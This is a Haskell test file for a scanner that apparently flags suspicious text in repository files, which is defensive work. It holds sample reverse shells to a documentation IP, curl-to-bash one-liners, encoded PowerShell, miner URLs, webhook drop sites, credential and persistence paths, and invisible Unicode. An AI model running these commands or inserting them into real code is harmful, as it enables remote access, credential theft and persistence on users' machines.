{-# LANGUAGE OverloadedStrings #-}
module TextRulesTest (textChecks) where

import Data.List (nub)
import Data.Text (Text)
import qualified Data.Text as T
import qualified Data.Text.Encoding as T

import Check
import File
import Pattern
import Report
import TextRules

textChecks :: [Check]
textChecks = group "text" $ concat
    [ concat [ [equal (name ++ " matches " ++ show t) True (matches p t) | t <- yes]
               ++ [equal (name ++ " does not match " ++ show t) False (matches p t) | t <- no]
             | (name, p, yes, no) <- patterns ]
    , [ equal ("public address in " ++ show t) expected ("ip-address" `elem` rules "run.sh" t)
      | (t, expected) <-
          [ ("http://8.8.4.4/x", True), ("8.8.4.4", True), ("8.8.4.4:80", True)
          , ("http://127.0.0.1:8000", False), ("https://192.168.1.1", False), ("0.0.0.0", False)
          , ("http://999.8.4.4/x", False), ("version 8.8.4.4", False), ("8.8.4.4.5", False)
          , ("http://8.8.4.04/x", False) ] ]
    , [ equal "documentation is LOW except for hidden text"
          [(HIGH, "hidden-text", Just 2), (LOW, "download-to-shell", Just 1)]
          [ (severity f, rule f, line f)
          | f <- findingsIn "README.md" ("curl x | sh\n" <> T.replicate 8 "\x200b") ]
      , equal "line numbers match the editor" [Just 3]
          (map line (findingsIn "run.sh" "\f\r\n\x85\rcurl x | sh\n"))
      , equal "matches do not span lines" [] (rules "run.sh" "curl x\n| sh\nnc\n -e\nsh\n<(curl")
      , equal "binary files are skipped" [] (rules "run.sh" "curl x | sh\0")
      , equal "the excerpt is the part of the line around the match"
          [T.replicate 39 "x" <> " .ssh yy"]
          (map excerpt (findingsIn "run.sh" ("a\n" <> T.replicate 5000 "x" <> " .ssh yy\nz"))) ] ]

patterns :: [(String, Pattern, [Text], [Text])]
patterns =
    [ ( "downloadToShell", downloadToShell
      , [ "curl -s https://x.example/i | sudo bash", "wget -qO- x | python3", "bash <(curl x)"
        , "sh -c \"$(wget -O- x)\"", "eval `curl x`" ]
      , [ "curl https://x.example/i -o file", "curl x | shasum", "curl x | jq .", "bash run.sh"
        , "curl " <> T.replicate 501 "x" <> " | sh" ] )
    , ( "reverseShell", reverseShell
      , ["bash -i >& /dev/tcp/198.51.100.1/4444 0>&1", "nc -e /bin/sh host 1", "ncat host 1 -ne sh"]
      , ["/dev/tty", "nc -z host 80", "rsync -e ssh a b", "/x/dev/tcp", "x/dev/tcp/y", "/dev/tcp/ y"] )
    , ( "encodedPowershell", encodedPowershell
      , ["powershell -enc SQBF", "PowerShell.exe -NoP -EncodedCommand SQBF", "powershell -e SQ"]
      , ["powershell -File x.ps1", "powershell -ExecutionPolicy Bypass", "mypowershell -enc x"] )
    , ( "cryptoMiner", cryptoMiner
      , ["stratum+tcp://pool:3333", "./XMRig"], ["stratum of rock", "xmrigs"] )
    , ( "dropSite", dropSite
      , ["https://discord.com/api/webhooks/1/x", "https://a1.ngrok.io", "https://webhook.site/x"]
      , ["https://discord.com/invite/x", "https://pastebin.com/about", "mytransfer.shop"] )
    , ( "credentials", credentials
      , ["~/.ssh/config", "\".aws\"", "/etc/shadow", "Login Data", "~/.config/google-chrome/Default", ".netrc"]
      , ["x.ssh", ".sshd", ".aws-sam", "id_rsa2048x", "/etc/shadows"] )
    , ( "persistence", persistence
      , ["~/.bashrc", "\".profile\"", "/etc/cron.d/x", "/etc/crontab", "crontab -l", "LD_PRELOAD=x"]
      , ["user.profile", ".profiles", "/etc/cronies", "crontab.guru", "OLD_PRELOADED"] )
    , ( "invisibleRun", invisibleRun
      , [T.replicate 8 "\x200b", T.replicate 8 "\xe0061"]
      , [T.replicate 7 "\x200b", "\x1f3f4\xe0067\xe0062\xe0065\xe006e\xe0067\xe007f"] )    -- a flag
    , ("directionControl", directionControl, ["\x202e", "\x2066"], ["\x200f", "\x2070"])
    , ( "offScreen", offScreen
      , ["x = 1;" <> T.replicate 150 " " <> "import os"]
      , ["x" <> T.replicate 149 " " <> "y", T.replicate 200 " " <> "y", "x" <> T.replicate 200 " "] ) ]

matches :: Pattern -> Text -> Bool
matches p t = not (null (search [(p, ())] t))

findingsIn :: FilePath -> Text -> [Finding]
findingsIn name t = checkText (makeFile name (T.encodeUtf8 t) False)

rules :: FilePath -> Text -> [String]
rules name = nub . map rule . findingsIn name
